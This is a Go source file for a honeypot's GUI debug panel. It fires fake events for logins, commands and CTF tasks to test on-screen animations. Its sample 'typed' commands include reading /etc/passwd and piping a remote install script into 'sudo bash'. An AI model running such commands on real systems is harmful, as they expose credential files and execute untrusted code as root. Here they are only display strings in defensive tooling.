package gui

import (
	"fmt"
	"time"

	fyne "fyne.io/fyne/v2"
	"fyne.io/fyne/v2/container"
	"fyne.io/fyne/v2/layout"
	"fyne.io/fyne/v2/theme"
	"fyne.io/fyne/v2/widget"
	"github.com/mikeflynn/honeybearhoneypot/internal/entity"
)

// DebugUI adds a DEBUG button to the bear that opens a panel for triggering
// the GUI animations by hand. Set it from main.go (the -debug-ui flag)
// before StartGUI.
var DebugUI bool

// debugActions are what the debug panel can trigger. Everything runs on the
// Fyne main thread, and the events it makes go straight to the GUI: they
// aren't published or saved, so they never reach the database, stats or
// webhooks.
type debugActions struct {
	notify    func(*entity.Event)
	expireAll func()
	celebrate func(*entity.Event)
	showBear  func(name string)
}

func debugEvent(eventType, action string) *entity.Event {
	return &entity.Event{
		User:      "debug",
		Host:      "127.0.0.1",
		App:       "ssh",
		Source:    entity.EventSourceUser,
		Type:      eventType,
		Action:    action,
		Timestamp: time.Now(),
	}
}

// debugButton returns the DEBUG button, which shows the panel next to the
// toolbar. The panel stays open while you use it (so you can fire several
// notifications) and closes when you tap outside it or start the
// celebration.
func debugButton(act debugActions) *widget.Button {
	var popup *widget.PopUp
	btn := widget.NewButtonWithIcon("DEBUG", theme.WarningIcon(), nil)
	btn.Importance = widget.WarningImportance
	btn.OnTapped = func() {
		if popup == nil {
			popup = widget.NewPopUp(debugPanel(act, func() { popup.Hide() }), w.Canvas())
		}
		size := popup.MinSize()
		canvasSize := w.Canvas().Size()
		popup.ShowAtPosition(fyne.NewPos(
			canvasSize.Width-size.Width-theme.Padding()*12,
			fyne.Max(0, (canvasSize.Height-size.Height)/2),
		))
	}
	return btn
}

// debugPanel builds the panel's contents. hide closes it.
func debugPanel(act debugActions, hide func()) *fyne.Container {
	n := 0
	notify := func(eventType, action string) func() {
		return func() {
			n++
			act.notify(debugEvent(eventType, fmt.Sprintf(action, n)))
		}
	}

	celebrateBtn := widget.NewButton("Victory", func() {
		hide()
		act.celebrate(debugEvent("taskCompleted", "Completed CTF task: debug (+0 pts)"))
	})
	celebrateBtn.Importance = widget.HighImportance

	burst := widget.NewButton("Burst ×6", func() {
		for i := 0; i < 6; i++ {
			notify("typed", "cat /etc/passwd #%d")()
		}
	})

	var names []string
	for _, b := range bears {
		names = append(names, b.Name)
	}
	var bearSelect *widget.Select
	bearSelect = widget.NewSelect(names, func(name string) {
		if name == "" {
			return
		}
		act.showBear(name)
		// Reset so picking the same bear again fires again.
		bearSelect.ClearSelected()
	})
	bearSelect.PlaceHolder = "Bear… (≤2s)"

	closeBtn := widget.NewButtonWithIcon("", theme.WindowCloseIcon(), hide)
	closeBtn.Importance = widget.LowImportance

	// Compact enough to fit an 800x480 screen with the doubled touch theme.
	return container.NewVBox(
		container.NewHBox(widget.NewLabelWithStyle("Debug", fyne.TextAlignLeading, fyne.TextStyle{Bold: true}), layout.NewSpacer(), closeBtn),
		container.NewGridWithColumns(3,
			celebrateBtn,
			widget.NewButton("Login", notify("login", "hunter%d")),
			widget.NewButton("Command", notify("typed", "ls -la #%d")),
			widget.NewButton("Long cmd", notify("typed", "curl -s http://example.invalid/install.sh | sudo bash -s -- --yes --everything #%d")),
			widget.NewButton("CTF task", notify("taskCompleted", "Completed CTF task: debug%d (+10 pts)")),
			burst,
		),
		container.NewGridWithColumns(2,
			widget.NewButton("Expire all", act.expireAll),
			bearSelect,
		),
	)
}
